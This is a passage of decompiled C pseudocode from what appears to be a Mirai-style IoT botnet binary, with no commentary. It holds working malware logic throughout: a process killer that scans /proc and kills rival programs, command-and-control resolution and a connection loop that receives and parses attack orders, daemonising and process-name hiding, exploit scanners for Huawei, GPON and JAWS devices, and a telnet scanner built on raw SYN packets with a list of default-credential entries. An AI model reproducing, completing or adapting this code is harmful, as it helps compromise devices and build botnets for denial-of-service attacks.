              iVar15 = iVar17 + 0x518;
            } while (*(int *)(iVar17 + 8) != 0);
          }
          if (iVar17 == 0) break;
          *(uint *)(iVar17 + 0xc) = local_72a;
          *(undefined2 *)(iVar17 + 0x10) = 0x5000;
          jaws_setup_connection();
        }
LAB_000118f8:
        local_cc.fds_bits[0] = 0;
        iVar6 = 4;
        do {
          iVar17 = iVar6 + 4;
          *(undefined4 *)((int)local_cc.fds_bits + iVar6) = 0;
          iVar6 = iVar17;
        } while (iVar17 != 0x80);
        local_14c.fds_bits[0] = 0;
        iVar6 = 4;
        do {
          iVar17 = iVar6 + 4;
          *(undefined4 *)((int)local_14c.fds_bits + iVar6) = 0;
          iVar6 = iVar17;
        } while (iVar17 != 0x80);
        uVar13 = 0;
        uVar10 = 0;
        local_2c[0] = 0;
        do {
          iVar15 = *DAT_00011d44;
          iVar6 = local_2c[0] * 0x518;
          iVar17 = iVar6 + iVar15;
          if (*(int *)(iVar17 + 8) != 0) {
            if ((uint)(*DAT_00011d40 - *(int *)(iVar17 + 4)) < 6) {
              if (*(int *)(iVar17 + 8) - 1U < 3) {
                uVar18 = *(uint *)(iVar6 + iVar15);
                local_14c.fds_bits[uVar18 >> 5] =
                     local_14c.fds_bits[uVar18 >> 5] | 1 << (uVar18 & 0x1f);
                if ((int)uVar10 < (int)uVar18) {
                  uVar10 = uVar18;
                }
              }
              else {
                uVar18 = *(uint *)(iVar6 + iVar15);
                if ((int)uVar13 < (int)uVar18) {
                  uVar13 = uVar18;
                }
                local_cc.fds_bits[uVar18 >> 5] =
                     local_cc.fds_bits[uVar18 >> 5] | 1 << (uVar18 & 0x1f);
              }
            }
            else {
              close(*(int *)(iVar6 + iVar15));
              *(undefined4 *)(iVar6 + iVar15) = 0xffffffff;
              *(undefined4 *)(iVar17 + 8) = 0;
              util_zero(iVar17 + 0x18,0x100);
            }
          }
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < 0x100);
        local_3c.tv_sec = 1;
        if ((int)uVar10 < (int)uVar13) {
          uVar10 = uVar13;
        }
        local_3c.tv_usec = 0;
        select(uVar10 + 1,&local_cc,&local_14c,(fd_set *)0x0,&local_3c);
        tVar7 = time((time_t *)0x0);
        local_2c[0] = 0;
        *DAT_00011d40 = tVar7;
        do {
          iVar17 = *DAT_00011d44;
          iVar6 = local_2c[0] * 0x518;
          uVar10 = *(uint *)(iVar6 + iVar17);
          piVar16 = (int *)(iVar6 + iVar17);
          if (uVar10 != 0xffffffff) {
            iVar15 = (uVar10 >> 5) * 4;
            uVar13 = uVar10 & 0x1f;
            if ((local_14c.fds_bits[uVar10 >> 5] >> uVar13 & 1U) == 0) {
LAB_00011aac:
              if ((*(int *)((int)local_cc.fds_bits + iVar15) >> uVar13 & 1U) != 0) {
                while (piVar16[2] != 0) {
                  if (piVar16[5] == 0x100) {
                    memmove(piVar16 + 6,piVar16 + 0x16,0xc0);
                    piVar16[5] = piVar16[5] + -0x40;
                  }
                  piVar14 = piVar16 + 6;
                  *piVar11 = 0;
                  pvVar8 = (void *)((int)piVar14 + piVar16[5]);
                  sVar12 = recv(*piVar16,pvVar8,0x100 - piVar16[5],0x4000);
                  if (sVar12 < 1) {
                    if (sVar12 == 0) {
                      *piVar11 = 0x68;
                    }
                    else {
                      if (sVar12 != -1) goto LAB_00011c40;
                      if (*piVar11 == 0xb) break;
                    }
                    if (piVar16[2] != 2) {
                      close(*piVar16);
                      piVar16[2] = 0;
                      *piVar16 = -1;
                      util_zero(piVar14,0x100);
                      break;
                    }
                    close(*piVar16);
                    jaws_setup_connection(piVar16);
                  }
                  else {
                    iVar6 = 0;
                    do {
                      if (*(char *)(iVar6 + (int)pvVar8) == '\0') {
                        *(undefined1 *)(iVar6 + (int)pvVar8) = 0x41;
                      }
                      iVar6 = iVar6 + 1;
                    } while (iVar6 != sVar12);
LAB_00011c40:
                    tVar7 = *DAT_00011d40;
                    piVar16[5] = piVar16[5] + sVar12;
                    piVar16[1] = tVar7;
                    iVar6 = util_strlen(piVar14);
                    *(undefined1 *)((int)piVar16 + iVar6 + 0x18) = 0;
                  }
                }
              }
            }
            else {
              local_34 = 4;
              local_30 = 0;
              iVar15 = getsockopt(uVar10,1,4,&local_30,&local_34);
              if (iVar15 == 0 && local_30 == 0) {
                if (piVar16[2] == 2) {
                  piVar14 = piVar16 + 0x46;
                  util_strcpy(piVar14,DAT_00011d50);
                  iVar15 = *(int *)(iVar6 + iVar17);
                  __n = util_strlen(piVar14);
                  send(iVar15,piVar14,__n,0x4000);
                  util_zero(piVar14,0x400);
                  util_zero(piVar16 + 6,0x100);
                  close(*(int *)(iVar6 + iVar17));
                  jaws_setup_connection(piVar16);
                  piVar16[2] = 3;
                  goto LAB_00011ac4;
                }
                if (piVar16[2] != 3) {
                  uVar13 = *(uint *)(iVar6 + iVar17) & 0x1f;
                  iVar15 = (*(uint *)(iVar6 + iVar17) >> 5) << 2;
                  piVar16[2] = 2;
                  goto LAB_00011aac;
                }
              }
              close(*(int *)(iVar6 + iVar17));
              *(undefined4 *)(iVar6 + iVar17) = 0xffffffff;
              piVar16[2] = 0;
            }
          }
LAB_00011ac4:
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < 0x100);
      } while( true );
    }
    close(*DAT_00011d48);
  }
  exit(0);
}

// ---- killer_kill @ 00011d54 ----

void killer_kill(void)

{
  if (0 < *DAT_00011d7c) {
    kill(*DAT_00011d7c,9);
  }
  return;
}

// ---- killer_kill_by_port @ 000121fc ----

undefined1 killer_kill_by_port(undefined4 param_1)

{
  undefined1 uVar1;
  
  uVar1 = reclaim(param_1,0);
  return uVar1;
}

// ---- killer_init @ 000132fc ----
void killer_init(void)

{
  int iVar1;
  undefined4 *puVar2;
  int *piVar3;
  __pid_t _Var4;
  time_t tVar5;
  FILE *__stream;
  char *pcVar6;
  DIR *__dirp;
  dirent *pdVar7;
  long __pid;
  ssize_t sVar8;
  long *__ptr;
  int __fd;
  long lVar9;
  char *pcVar10;
  uint extraout_r1;
  uint extraout_r1_00;
  uint extraout_r1_01;
  uint extraout_r1_02;
  uint extraout_r1_03;
  uint uVar11;
  char cVar12;
  char *pcVar13;
  char cVar14;
  int iVar15;
  undefined4 uVar16;
  undefined4 uVar17;
  undefined4 *puVar18;
  int iVar19;
  uintmax_t uVar20;
  char acStack_69c [1024];
  char local_29c;
  char local_29b [511];
  char acStack_9c [64];
  undefined4 local_5c [9];
  char *local_38;
  char *local_2c [2];
  
  _Var4 = fork();
  if (_Var4 != 0) {
    if (0 < _Var4) {
      *DAT_00013870 = _Var4;
    }
    return;
  }
  setsid();
  _Var4 = getpid();
  *DAT_00013874 = _Var4;
  tVar5 = time((time_t *)0x0);
  *DAT_00013878 = tVar5;
  sleep(5);
  iVar1 = DAT_0001387c;
  puVar18 = (undefined4 *)(DAT_0001387c + 0x1ff8);
LAB_00013370:
  do {
    tVar5 = time((time_t *)0x0);
    puVar2 = DAT_00013880;
    if (0x77 < tVar5 - *DAT_00013878) {
      *DAT_00013878 = tVar5;
      *DAT_00013884 = 0;
      *puVar2 = 0;
    }
    *DAT_00013888 = 0;
    pcVar6 = DAT_00013890;
    iVar15 = DAT_0001388c;
    do {
      __stream = fopen(pcVar6,DAT_00013894);
      if (__stream != (FILE *)0x0) {
        pcVar6 = fgets(&local_29c,0x200,__stream);
        if (pcVar6 != (char *)0x0) {
LAB_000133e8:
          pcVar6 = fgets(&local_29c,0x200,__stream);
          if (pcVar6 != (char *)0x0) {
            do {
              if (0x7f < *DAT_00013888) break;
              iVar19 = 0;
              pcVar6 = &local_29c;
              cVar12 = local_29c;
              cVar14 = local_29c;
              if (local_29c != '\0') {
                cVar14 = '\x01';
              }
              while (cVar14 != '\0') {
                while (cVar12 == '\t' || cVar12 == ' ') {
                  pcVar6 = pcVar6 + 1;
                  cVar12 = *pcVar6;
                }
                if (cVar12 == '\0') break;
                pcVar10 = pcVar6;
                if (((cVar12 != ' ') && (cVar12 != '\t')) && (pcVar13 = pcVar6, cVar12 != '\n')) {
                  while( true ) {
                    pcVar13 = pcVar13 + 1;
                    cVar12 = *pcVar13;
                    cVar14 = cVar12;
                    if (cVar12 != '\0') {
                      cVar14 = '\x01';
                    }
                    pcVar10 = pcVar13;
                    if (cVar12 == ' ' || cVar12 == '\0') break;
                    if ((cVar12 == '\t') || (cVar12 == '\n')) goto LAB_000134a8;
                  }
                  if (cVar14 == '\0') goto LAB_000134b0;
                }
LAB_000134a8:
                pcVar13 = pcVar10 + 1;
                *pcVar10 = '\0';
LAB_000134b0:
                local_5c[iVar19] = pcVar6;
                cVar12 = *pcVar13;
                iVar19 = iVar19 + 1;
                cVar14 = cVar12;
                if (cVar12 != '\0') {
                  cVar14 = '\x01';
                }
                pcVar6 = pcVar13;
                if (0xb < iVar19) {
                  cVar14 = '\0';
                }
              }
              if ((iVar19 < 10) || (uVar20 = strtouq(local_38,(char **)0x0,10), uVar20 == 0))
              goto LAB_000133e8;
              iVar19 = *DAT_00013888;
              *(uintmax_t *)(iVar19 * 8 + DAT_00013898) = uVar20;
              *DAT_00013888 = iVar19 + 1;
              pcVar6 = fgets(&local_29c,0x200,__stream);
              if (pcVar6 == (char *)0x0) break;
            } while( true );
          }
        }
        fclose(__stream);
      }
      pcVar6 = *(char **)(iVar15 + 4);
    } while ((pcVar6 != (char *)0x0) && (iVar15 = iVar15 + 4, *DAT_00013888 < 0x80));
    iVar15 = 0;
    do {
      __dirp = opendir(DAT_0001389c);
      if (__dirp != (DIR *)0x0) goto LAB_00013580;
      iVar15 = iVar15 + 1;
      sleep(10);
    } while (iVar15 < 5);
  } while( true );
LAB_00013580:
  pdVar7 = readdir(__dirp);
  if (pdVar7 != (dirent *)0x0) {
    do {
      if ((9 < (byte)pdVar7->d_name[0] - 0x30) ||
         (__pid = strtol(pdVar7->d_name,(char **)0x0,10), __pid < 2)) goto LAB_00013580;
      snprintf(acStack_9c,0x40,DAT_000138a0,__pid);
      iVar15 = open(acStack_9c,0);
      uVar11 = extraout_r1;
      if (iVar15 == -1) {
LAB_00013674:
        uVar20 = (ulonglong)uVar11 << 0x20;
        uVar17 = 0;
      }
      else {
        sVar8 = read(iVar15,acStack_69c,0x3ff);
        close(iVar15);
        uVar11 = extraout_r1_00;
        if ((((sVar8 < 0) || (acStack_69c[sVar8] = '\0', sVar8 == 0)) ||
            (pcVar6 = rindex(acStack_69c,0x29), uVar11 = extraout_r1_01, pcVar6 == (char *)0x0)) ||
           (pcVar6 = strtok(pcVar6 + 1,DAT_000138a4), uVar11 = extraout_r1_02, pcVar6 == (char *)0x0
           )) goto LAB_00013674;
        iVar15 = 1;
        do {
          pcVar6 = strtok((char *)0x0,DAT_000138a4);
          iVar15 = iVar15 + 1;
          uVar11 = extraout_r1_03;
          if (pcVar6 == (char *)0x0) goto LAB_00013674;
        } while (iVar15 != 0x14);
        uVar20 = strtouq(pcVar6,(char **)0x0,10);
        uVar17 = (undefined4)(uVar20 >> 0x20);
      }
      uVar16 = (undefined4)uVar20;
      iVar15 = inspect_pid(__pid,(int)(uVar20 >> 0x20),uVar16,uVar17);
      if (iVar15 == 0) goto LAB_00013580;
      __ptr = (long *)malloc(0x800);
      if (__ptr == (long *)0x0) {
        kill(__pid,9);
      }
      else {
        *__ptr = __pid;
        iVar15 = 1;
        iVar19 = 0;
        do {
          _Var4 = __ptr[iVar19];
          kill(_Var4,9);
          snprintf(acStack_9c,0x40,DAT_000138a8,_Var4,_Var4);
          __fd = open(acStack_9c,0);
          iVar19 = iVar19 + 1;
          if (__fd != -1) {
            sVar8 = read(__fd,acStack_69c,0x3ff);
            close(__fd);
            if ((-1 < sVar8) && (acStack_69c[sVar8] = '\0', sVar8 != 0)) {
              local_2c[0] = (char *)0x0;
              pcVar10 = acStack_69c;
              pcVar6 = DAT_000138a4;
              while (pcVar6 = strtok_r(pcVar10,pcVar6,local_2c), pcVar6 != (char *)0x0) {
                lVar9 = strtol(pcVar6,(char **)0x0,10);
                pcVar6 = DAT_000138a4;
                pcVar10 = (char *)0x0;
                if (iVar15 < 0x200 && 0 < lVar9) {
                  __ptr[iVar15] = lVar9;
                  iVar15 = iVar15 + 1;
                }
              }
            }
          }
        } while (iVar19 < iVar15);
        free(__ptr);
      }
      iVar15 = *DAT_00013884;
      if (0x1ff < iVar15) {
        memmove(DAT_0001387c,DAT_0001387c + 0x10,0x1ff0);
        iVar15 = DAT_0001387c;
        *puVar18 = uVar16;
        *(undefined4 *)(iVar1 + 0x1ffc) = uVar17;
        *(long *)(iVar15 + 0x1ff0) = __pid;
        goto LAB_00013580;
      }
      iVar19 = iVar15 * 0x10 + DAT_0001387c;
      *(long *)(iVar15 * 0x10 + DAT_0001387c) = __pid;
      piVar3 = DAT_00013884;
      *(undefined4 *)(iVar19 + 8) = uVar16;
      *(undefined4 *)(iVar19 + 0xc) = uVar17;
      *piVar3 = iVar15 + 1;
      pdVar7 = readdir(__dirp);
      if (pdVar7 == (dirent *)0x0) break;
    } while( true );
  }
  closedir(__dirp);
  sleep(5);
  goto LAB_00013370;
}

// ---- resolve_cnc_addr @ 00013a24 ----

void resolve_cnc_addr(void)

{
  int iVar1;
  undefined1 *puVar2;
  undefined4 uVar3;
  int extraout_r1;
  int iVar4;
  
  table_unlock_val(0x28);
  table_retrieve_val(0x28,0);
  puVar2 = (undefined1 *)resolv_lookup();
  table_lock_val(0x28);
  if (puVar2 != (undefined1 *)0x0) {
    iVar4 = *(int *)(puVar2 + 4);
    uVar3 = rand_next();
    __aeabi_uidivmod(uVar3,*puVar2);
    iVar1 = DAT_00013a8c;
    *(undefined4 *)(DAT_00013a8c + 4) = *(undefined4 *)(iVar4 + extraout_r1 * 4);
    resolv_entries_free(puVar2);
    *(undefined2 *)(iVar1 + 2) = 0x12e9;
  }
  return;
}

// ---- main @ 00013cd0 ----

undefined4 main(int param_1,undefined4 *param_2)

{
  sockaddr *psVar1;
  undefined4 *puVar2;
  uint *puVar3;
  uint *puVar4;
  undefined1 uVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  void *__buf;
  __pid_t _Var9;
  uint uVar10;
  int *piVar11;
  ssize_t sVar12;
  uint uVar13;
  int extraout_r1;
  undefined4 uVar14;
  int local_59c;
  undefined1 auStack_598 [1024];
  fd_set local_198;
  fd_set local_118;
  undefined1 auStack_98 [32];
  undefined1 auStack_78 [32];
  sockaddr sStack_58;
  timeval local_48;
  timeval tStack_40;
  socklen_t local_38;
  socklen_t local_34;
  size_t local_30;
  ushort local_2a [3];
  
  local_30 = 0;
  sigemptyset((sigset_t *)&tStack_40);
  sigaddset((sigset_t *)&tStack_40,2);
  sigprocmask(0,(sigset_t *)&tStack_40,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,DAT_0001443c);
  uVar6 = util_local_addr();
  puVar2 = DAT_00014444;
  psVar1 = DAT_00014440;
  builtin_strncpy(psVar1->sa_data + 2,"\x1f85B",4);
  *puVar2 = uVar6;
  psVar1->sa_data[0] = '\0';
  psVar1->sa_data[1] = '\x17';
  psVar1->sa_family = 2;
  table_init();
  puVar2 = DAT_00014448;
  *DAT_00014448 = DAT_0001444c;
  ensure_single_instance();
  rand_init();
  util_zero(auStack_98,0x20);
  if ((param_1 == 2) && (iVar7 = util_strlen(param_2[1]), iVar7 < 0x20)) {
    util_strcpy(auStack_98,param_2[1]);
    uVar14 = param_2[1];
    uVar6 = util_strlen(uVar14);
    util_zero(uVar14,uVar6);
  }
  util_strcpy(*param_2,DAT_00014450);
  uVar6 = rand_next();
  iVar7 = util_strlen(*param_2);
  iVar8 = util_strlen(*param_2);
  __aeabi_uidivmod(uVar6,0x14 - iVar7);
  rand_alphastr(auStack_78,iVar8 + extraout_r1);
  auStack_78[iVar8 + extraout_r1] = 0;
  prctl(0xf,DAT_00014454);
  table_unlock_val(1);
  __buf = (void *)table_retrieve_val(1,&local_30);
  write(1,__buf,local_30);
  write(1,DAT_00014458,1);
  table_lock_val(1);
  _Var9 = fork();
  if (0 < _Var9) {
    return 0;
  }
  _Var9 = setsid();
  close(0);
  close(1);
  close(2);
  attack_init();
  ioctl_keepalive();
  puVar3 = DAT_0001445c;
  scanner_init();
  jaws_scanner();
  huaweiscanner_scanner_init();
  gpon443_scanner();
  killer_init();
  local_59c = 0;
LAB_00013ee4:
  while( true ) {
    do {
      while( true ) {
        do {
          puVar4 = DAT_0001445c;
          local_118.fds_bits[0] = 0;
          iVar7 = 4;
          do {
            iVar8 = iVar7;
            *(undefined4 *)((int)local_118.fds_bits + iVar8) = 0;
            iVar7 = iVar8 + 4;
          } while (iVar8 + 4 != 0x80);
          local_198.fds_bits[0] = 0;
          iVar8 = iVar8 + -0x78;
          do {
            *(undefined4 *)((int)local_198.fds_bits + iVar8) = 0;
            iVar8 = iVar8 + 4;
          } while (iVar8 != 0x80);
          uVar10 = *DAT_00014460;
          if (uVar10 != 0xffffffff) {
            local_118.fds_bits[uVar10 >> 5] = local_118.fds_bits[uVar10 >> 5] | 1 << (uVar10 & 0x1f)
            ;
          }
          if (*puVar3 == 0xffffffff) {
            uVar10 = socket(2,1,0);
            *puVar4 = uVar10;
            if (uVar10 != 0xffffffff) {
              uVar13 = fcntl(uVar10,3,0);
              fcntl(uVar10,4,uVar13 | 0x800);
              if ((code *)*puVar2 != (code *)0x0) {
                (*(code *)*puVar2)();
              }
              psVar1 = DAT_00014440;
              uVar10 = *puVar4;
              *DAT_00014464 = '\x01';
              connect(uVar10,psVar1,0x10);
            }
          }
          if (*DAT_00014464 == '\0') {
            uVar10 = *puVar3;
            local_118.fds_bits[uVar10 >> 5] = local_118.fds_bits[uVar10 >> 5] | 1 << (uVar10 & 0x1f)
            ;
          }
          else {
            uVar10 = *puVar3;
            local_198.fds_bits[uVar10 >> 5] = local_198.fds_bits[uVar10 >> 5] | 1 << (uVar10 & 0x1f)
            ;
          }
          if ((int)uVar10 < (int)*DAT_00014460) {
            uVar10 = *DAT_00014460;
          }
          local_48.tv_sec = 10;
          local_48.tv_usec = 0;
          iVar7 = select(uVar10 + 1,&local_118,&local_198,(fd_set *)0x0,&local_48);
        } while (iVar7 == -1);
        if (iVar7 == 0) {
          iVar7 = local_59c +
                  ((int)((ulonglong)((longlong)DAT_00014468 * (longlong)local_59c) >> 0x20) -
                  (local_59c >> 0x1f)) * -6;
          local_59c = local_59c + 1;
          local_2a[0] = 0;
          if (iVar7 == 0) {
            send(*puVar3,local_2a,2,0x4000);
          }
        }
        puVar4 = DAT_0001445c;
        uVar10 = *DAT_00014460;
        if ((uVar10 != 0xffffffff) &&
           ((local_118.fds_bits[uVar10 >> 5] >> (uVar10 & 0x1f) & 1U) != 0)) {
          local_34 = 0x10;
          accept(uVar10,&sStack_58,&local_34);
          scanner_kill();
          huaweiscanner_scanner_kill();
          gpon443_kill();
          jaws_kill();
          killer_kill();
          attack_kill_all();
          kill(-_Var9,9);
          exit(0);
        }
        if (*DAT_00014464 == '\0') break;
        uVar10 = *puVar3;
        iVar7 = local_198.fds_bits[uVar10 >> 5];
        *DAT_00014464 = '\0';
        puVar4 = DAT_0001445c;
        if ((iVar7 >> (uVar10 & 0x1f) & 1U) == 0) {
          if (uVar10 != 0xffffffff) {
            close(uVar10);
          }
          *puVar4 = 0xffffffff;
          sleep(1);
        }
        else {
          local_34 = 0;
          local_38 = 4;
          getsockopt(uVar10,1,4,&local_34,&local_38);
          if (local_34 == 0) {
            uVar5 = util_strlen(auStack_98);
            local_2a[0] = CONCAT11(local_2a[0]._1_1_,uVar5);
            uVar6 = util_local_addr();
            *DAT_00014444 = uVar6;
            send(*puVar4,DAT_00014470,4,0x4000);
            send(*puVar4,local_2a,1,0x4000);
            if ((byte)local_2a[0] != 0) {
              send(*puVar4,auStack_98,(uint)(byte)local_2a[0],0x4000);
            }
          }
          else {
            close(*puVar4);
            *puVar4 = 0xffffffff;
            uVar10 = rand_next();
            sleep(uVar10 + (uint)((ulonglong)uVar10 * (ulonglong)DAT_0001446c >> 0x23) * -10 + 1);
          }
        }
      }
      uVar10 = *puVar3;
    } while ((uVar10 == 0xffffffff) ||
            ((local_118.fds_bits[uVar10 >> 5] >> (uVar10 & 0x1f) & 1U) == 0));
    local_2a[0] = 0;
    piVar11 = __GI___errno_location();
    *piVar11 = 0;
    sVar12 = recv(*puVar4,local_2a,2,0x4002);
    if (sVar12 == -1) goto LAB_0001434c;
    if (sVar12 == 0) break;
    if (local_2a[0] == 0) {
      recv(*puVar4,local_2a,2,0x4000);
    }
    else {
      uVar10 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
      local_2a[0] = (ushort)uVar10;
      if (uVar10 < 0x401) {
        *piVar11 = 0;
        sVar12 = recv(*puVar4,auStack_598,uVar10,0x4002);
        if (sVar12 == -1) goto LAB_0001434c;
        if (sVar12 == 0) break;
        recv(*puVar4,local_2a,2,0x4000);
        uVar10 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
        local_2a[0] = (ushort)uVar10;
        recv(*puVar4,auStack_598,uVar10,0x4000);
        if (local_2a[0] != 0) {
          attack_parse(auStack_598);
        }
      }
      else {
        close(*puVar4);
        *puVar4 = 0xffffffff;
      }
    }
  }
LAB_0001435c:
  if (*puVar3 != 0xffffffff) {
    close(*puVar3);
  }
  *DAT_0001445c = 0xffffffff;
  sleep(1);
  goto LAB_00013ee4;
LAB_0001434c:
  if (*piVar11 == 4 || *piVar11 == 0xb) goto LAB_00013ee4;
  goto LAB_0001435c;
}

// ---- scanner_kill @ 00014c80 ----

void scanner_kill(void)

{
  kill(*DAT_00014ca4,9);
  return;
}

// ---- setup_connection @ 00014ca8 ----

void setup_connection(int param_1)

{
  int iVar1;
  uint uVar2;
  undefined4 uVar3;
  sockaddr local_20;
  
  local_20.sa_family = 0;
  local_20.sa_data[0] = '\0';
  local_20.sa_data[1] = '\0';
  local_20.sa_data[2] = '\0';
  local_20.sa_data[3] = '\0';
  local_20.sa_data[4] = '\0';
  local_20.sa_data[5] = '\0';
  local_20.sa_data[6] = '\0';
  local_20.sa_data[7] = '\0';
  local_20.sa_data[8] = '\0';
  local_20.sa_data[9] = '\0';
  local_20.sa_data[10] = '\0';
  local_20.sa_data[0xb] = '\0';
  local_20.sa_data[0xc] = '\0';
  local_20.sa_data[0xd] = '\0';
  if (*(int *)(param_1 + 4) != -1) {
    close(*(int *)(param_1 + 4));
  }
  iVar1 = socket(2,1,0);
  *(int *)(param_1 + 4) = iVar1;
  if (iVar1 != -1) {
    *(undefined4 *)(param_1 + 0x18) = 0;
    util_zero(param_1 + 0x1c,0x100);
    iVar1 = *(int *)(param_1 + 4);
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    uVar3 = *DAT_00014d6c;
    *(undefined4 *)(param_1 + 0xc) = 1;
    *(undefined4 *)(param_1 + 8) = uVar3;
    local_20.sa_data._2_4_ = *(undefined4 *)(param_1 + 0x10);
    local_20.sa_data._0_2_ = *(undefined2 *)(param_1 + 0x14);
    local_20.sa_family = 2;
    connect(*(int *)(param_1 + 4),&local_20,0x10);
  }
  return;
}

// ---- scanner_init @ 00014ed0 ----

void scanner_init(void)

{
  byte *pbVar1;
  byte *pbVar2;
  undefined2 uVar3;
  __pid_t _Var4;
  int iVar5;
  time_t tVar6;
  void *pvVar7;
  uint uVar8;
  uint uVar9;
  int *piVar10;
  ssize_t sVar11;
  undefined4 uVar12;
  undefined1 *puVar13;
  undefined4 uVar14;
  uint uVar15;
  uint uVar16;
  int *__buf;
  uint extraout_r1;
  int extraout_r1_00;
  size_t __n;
  char cVar17;
  byte bVar18;
  int iVar19;
  char *pcVar20;
  int *piVar21;
  int *piVar22;
  undefined4 *puVar23;
  int *piVar24;
  uint uVar25;
  int iVar26;
  bool bVar27;
  int local_758;
  undefined1 auStack_74a [9];
  char local_741;
  uint local_73e;
  int local_73a;
  short local_736;
  ushort local_734;
  uint local_72e;
  byte local_729;
  fd_set local_160;
  fd_set local_e0;
  sockaddr local_60;
  int aiStack_4d [2];
  timeval local_44;
  socklen_t local_3c;
  uint local_38;
  int local_34;
  undefined1 auStack_2d [3];
  undefined2 local_2a [3];
  
  _Var4 = fork();
  *DAT_00015ed4 = _Var4;
  if (0 < _Var4 || _Var4 == -1) {
    return;
  }
  iVar5 = util_local_addr();
  *DAT_00015ed8 = iVar5;
  rand_init();
  tVar6 = time((time_t *)0x0);
  *DAT_00015edc = tVar6;
  pvVar7 = calloc(0x80,0x120);
  *DAT_00015ee0 = (int)pvVar7;
  local_34 = 0;
  do {
    iVar26 = *DAT_00015ee0;
    iVar5 = local_34 * 0x120;
    iVar19 = local_34 * 0x120;
    local_34 = local_34 + 1;
    *(undefined4 *)(iVar5 + iVar26 + 4) = 0xffffffff;
    *(undefined4 *)(iVar19 + iVar26 + 0xc) = 0;
  } while (local_34 < 0x80);
  iVar5 = socket(2,3,6);
  *DAT_00015ee4 = iVar5;
  if (iVar5 != -1) {
    uVar8 = fcntl(iVar5,3,0);
    fcntl(iVar5,4,uVar8 | 0x800);
    local_34 = 1;
    iVar5 = setsockopt(*DAT_00015ee4,0,3,&local_34,4);
    if (iVar5 == 0) {
      do {
        uVar8 = rand_next();
        pbVar1 = DAT_00015ee8;
      } while (((uVar8 << 0x10) >> 0x18 | (uVar8 & 0xff) << 8) < 0x400);
      *DAT_00015ee8 = *DAT_00015ee8 & 0xf5 | 5;
      *pbVar1 = *pbVar1 & 0x4f | 0x40;
      pbVar1[2] = 0;
      pbVar1[3] = 0x28;
      uVar3 = rand_next();
      iVar5 = DAT_00015eec;
      pbVar1 = DAT_00015ee8;
      bVar18 = *(byte *)(DAT_00015eec + 0xc);
      *(undefined2 *)(DAT_00015ee8 + 4) = uVar3;
      pbVar1[8] = 0x40;
      pbVar1[9] = 6;
      *(byte *)(iVar5 + 0xc) = bVar18 & 0x5f | 0x50;
      *(undefined2 *)(iVar5 + 2) = 0x1700;
      *(short *)(pbVar1 + 0x14) = (short)uVar8;
      uVar3 = rand_next();
      iVar5 = DAT_00015eec;
      pbVar1 = (byte *)(DAT_00015eec + 0xd);
      *(undefined2 *)(DAT_00015eec + 0xe) = uVar3;
      uVar14 = DAT_00015ef0;
      *(byte *)(iVar5 + 0xd) = *pbVar1 | 2;
      add_auth_entry(DAT_00015ef4,uVar14,10);
      add_auth_entry(DAT_00015ef4,DAT_00015ef8,10);
      add_auth_entry(DAT_00015ef4,DAT_00015efc,10);
      add_auth_entry(DAT_00015f00,DAT_00015f00,1);
      add_auth_entry(DAT_00015f04,DAT_00015f04,1);
      add_auth_entry(DAT_00015f08,DAT_00015f08,1);
      add_auth_entry(DAT_00015f0c,DAT_00015f0c,1);
      add_auth_entry(DAT_00015f10,DAT_00015f10,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f14,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f18,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f1c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f20,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f24,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f28,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f2c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f30,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f34,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f38,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f3c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f40,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f44,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f48,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ef4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f4c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f00,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f50,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f54,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f58,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f5c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f60,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f64,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f68,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f6c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f04,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f70,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f74,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f78,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f7c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f80,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f84,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f88,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f8c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f90,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f94,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f98,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f9c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fa0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fa4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fa8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fac,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fb0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fb4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fb8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fbc,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fc0,1);
